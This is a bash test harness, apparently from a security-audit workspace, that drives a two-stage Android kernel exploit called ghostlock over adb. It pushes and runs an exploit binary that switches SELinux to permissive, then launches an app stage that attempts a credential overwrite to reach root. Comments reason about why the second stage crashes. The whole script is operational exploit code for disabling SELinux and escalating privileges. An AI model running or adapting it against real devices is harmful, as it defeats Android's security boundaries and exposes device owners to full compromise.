#!/usr/bin/env bash
# Decisive test: is init_task pollution the app-domain killer?
#
# The four domains line up like this:
#   shell      W1 owner = leaked REAL task  -> full chain
#   runas_app  W1 owner = leaked REAL task  -> W1 lands, 7 W2 walks, no W1 crash
#   untrusted_app W1 owner = init_task      -> W1 lands, W2 dies
# and a PI walk rewrites its owner's PI tree in place, so walking init_task
# dirties a static, global task for the rest of the boot.
#
# Stage A turns SELinux off from the SHELL domain (--w1-only), which uses a real
# leaked task -- init_task is never walked.
# Stage B runs the APP domain with SKIP_W1=1 so it goes straight to W2 on a
# boot whose init_task is still clean.
#
# If W2 completes -> init_task pollution is the killer.
# If W2 still dies -> the killer is elsewhere and W1 is exonerated.
export MSYS_NO_PATHCONV=1
set -u
W="E:/Users/Documents/Agent Workspace/security-audit/work"
P=io.github.ghostlock.dace
D=/data/local/tmp/gls

echo "=== A: shell-domain --w1-only (real-task owner, init_task untouched) ==="
echo "before: enforce=$(adb shell 'cat /sys/fs/selinux/enforce' 2>/dev/null | tr -d '\r')"
adb shell "mkdir -p $D" >/dev/null 2>&1
adb push "$W/gl234" $D/libghostlock64.so >/dev/null 2>&1
adb shell "chmod 755 $D/libghostlock64.so" >/dev/null 2>&1
adb shell "cd $D && GHOSTLOCK_HOME=/data/local/tmp GHOSTLOCK_CORE=3 GHOSTLOCK_TASK_LEAK=1 \
GHOSTLOCK_STATUS_FILE=/data/local/tmp/jailbreak/status \
./libghostlock64.so --w1-only" > "$W/it-$1-A.log" 2>&1
echo "after : enforce=$(adb shell 'cat /sys/fs/selinux/enforce' 2>/dev/null | tr -d '\r')"
grep -aE "owner pool|task override|Write 1 complete|w1-only" "$W/it-$1-A.log" | sed 's/^\[\*\] //;s/^\[-\] //' | head -6

if [ "$(adb shell 'cat /sys/fs/selinux/enforce' 2>/dev/null | tr -d '\r')" != "0" ]; then
  echo "ABORT: stage A did not make the device permissive"
  exit 3
fi

echo "=== B: app domain, SKIP_W1=1 (no W1 walk at all) ==="
adb shell "am start -n $P/.MainActivity --es runner_env 'GHOSTLOCK_CORE=3;GHOSTLOCK_TASK_LEAK=1;GHOSTLOCK_LEAKS=6;GHOSTLOCK_PRESTEAL=1;GHOSTLOCK_FLUSH=3;GHOSTLOCK_SKIP_W1=1;GHOSTLOCK_FORCE_W1=0'" >/dev/null 2>&1
sleep 2
adb shell "run-as $P cat /data/user_de/0/$P/shared_prefs/ghostlock.jailbreak.xml" 2>/dev/null | tr -d '\r' | grep -o 'runner_env">[^<]*'
adb logcat -c
: > "$W/it-$1-B.log"
( sleep 5; adb shell "am force-stop $P"; adb shell "am start -n $P/.RunActivity --ez autorun true --es route app --ez dryrun false" >/dev/null 2>&1 ) &
timeout 300 adb logcat -v time >> "$W/it-$1-B.log" 2>&1
echo "capture ended lines=$(wc -l < "$W/it-$1-B.log")"
echo "--- stages ---"
grep -aE "SKIP_W1|FORCE_W1|W1: SELinux attempt|Write 1 complete|pre-W2|W2: cred attempt|HIT|MISS\(|cred pair|W2b|child is root|W3|exploit complete|owner pool:" "$W/it-$1-B.log" | sed 's/^.*google_poc_app( *[0-9]*): //' | head -20
